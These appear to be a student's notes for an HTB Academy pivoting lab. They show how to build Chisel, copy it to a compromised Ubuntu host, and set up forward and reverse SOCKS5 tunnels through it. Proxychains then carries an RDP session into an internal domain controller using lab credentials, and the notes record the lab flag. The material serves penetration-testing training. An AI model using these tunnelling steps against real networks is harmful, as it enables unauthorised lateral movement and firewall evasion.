SOCKS5 Tunneling with Chisel

HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)

What Chisel Is

Chisel is a TCP/UDP tunneling tool written in Go that transports data over HTTP, secured with SSH.

Creates a client-server tunnel connection, useful in firewall-restricted environments.
Good fit when the attack host can't directly reach an internal network, but a compromised pivot host can.
Scenario
Target: a Domain Controller at 172.16.5.19, on the internal 172.16.5.0/23 network.
The attack host has no direct route there.
The compromised Ubuntu server does have an interface on 172.16.5.0/23, so it becomes the pivot — running a Chisel server that listens and forwards traffic into that internal network.
Setup: Forward Mode (Server on the Pivot)
1. Clone and build Chisel
git clone https://github.com/jpillora/chisel.git
cd chisel
go build
Requires Go installed to build the binary.
Note: glibc version mismatches between target and workstation can cause build/run errors — compare library versions, or use a prebuilt release binary from the GitHub Releases page instead.
Worth being mindful of binary file size when transferring to targets (performance and detection). Useful references: Oxdf's "Tunneling with Chisel and SSF" blog post, and IppSec's Reddish walkthrough (Chisel section starts ~24:29).
2. Transfer the binary to the pivot host
scp chisel ubuntu@10.129.202.64:~/
3. Start the Chisel server on the pivot
./chisel server -v -p 1234 --socks5
Listens on port 1234.
--socks5 enables SOCKS5 mode, forwarding to any network reachable from the pivot (here, 172.16.5.0/23).
4. Connect the Chisel client from the attack host
./chisel client -v 10.129.202.64:1234 socks
Connects to the pivot's Chisel server.
Creates a TCP/UDP tunnel over HTTP, secured via SSH, between client and server.
Starts a local SOCKS listener on port 1080 on the attack host.
5. Point proxychains at the tunnel

Edit /etc/proxychains.conf, add:

socks5 127.0.0.1 1080

Confirm with:

tail -f /etc/proxychains.conf
6. Pivot to the internal target
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123

RDPs into the Domain Controller through the full Chisel + proxychains chain.

Setup: Reverse Mode (When Inbound Is Restricted)

If firewall rules block inbound connections to the compromised target, flip the direction: run the Chisel server on the attack host instead, and have the pivot connect out to it.

1. Start the Chisel server on the attack host, with --reverse
sudo ./chisel server --reverse -v -p 1234 --socks5
--reverse enables reverse tunnelling, allowing remotes prefixed with R (reversed).
R:socks makes the server listen on its default SOCKS port (1080) and terminate the connection at the client's internal SOCKS5 proxy.
2. Connect the Chisel client from the pivot host, using R:socks
./chisel client -v 10.10.14.17:1234 R:socks

The Ubuntu pivot host connects out to the attack host — no inbound connection to the pivot required.

3. Point proxychains at the tunnel (same as before)
socks5 127.0.0.1 1080
4. Pivot to the internal target (same as before)
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
Quick Command Reference
Command	Purpose
git clone https://github.com/jpillora/chisel.git + go build	Build the Chisel binary
scp chisel user@host:~/	Transfer binary to pivot
./chisel server -v -p <port> --socks5	Forward mode: server on pivot
./chisel client -v <pivot_ip>:<port> socks	Forward mode: client on attack host
./chisel server --reverse -v -p <port> --socks5	Reverse mode: server on attack host
./chisel client -v <attack_ip>:<port> R:socks	Reverse mode: client on pivot
socks5 127.0.0.1 1080 (in /etc/proxychains.conf)	Route proxychains through the Chisel tunnel
Key Takeaways
Forward mode: server runs on the pivot, client runs on the attack host — use when the pivot can accept inbound connections.
Reverse mode (--reverse + R:socks): server runs on the attack host, client runs on the pivot and connects out — use when inbound to the pivot is blocked.
Either way, the end result is the same: a local SOCKS5 proxy (port 1080 by default) on the attack host that proxychains can use.
Chisel tunnels over HTTP, secured by SSH — useful for blending in or getting through restrictive firewalls, similar in spirit to Socat but purpose-built for SOCKS tunneling with reverse support.
Watch binary size and glibc compatibility when building/transferring Chisel to a target.
My Notes / To Work On

Question 1
Using the concepts taught in this section, connect to the target and establish a SOCKS5 Tunnel that can be used to RDP into the domain controller (172.16.5.19, victor:pass@123). Submit the contents of C:\Users\victor\Documents\flag.txt as the answer.

> ssh ubuntu@10.129.202.64
> curl -s https://api.github.com/repos/jpillora/chisel/releases/latest \
  | grep "browser_download_url.*linux_amd64.gz" \
  | cut -d '"' -f 4 \
  | wget -i -

gunzip chisel_*_linux_amd64.gz
mv chisel_*_linux_amd64 chisel
chmod +x chisel
> sudo ./chisel server --reverse -v -p 1234 --socks5
>  tail -f /etc/proxychains.conf 

[ProxyList]
# add proxy here ...
# socks4    127.0.0.1 9050
socks5 127.0.0.1 1080

> scp -r chisel ubuntu@10.129.202.64:~/

Ubuntu@WEB01:~$ ./chisel client -v 10.10.17.56:1234 R:socks

> proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
PS C:\Users\victor\Documents>  Get-Content .\flag.txt.txt
Th3$eTunne1$@rent8oring!
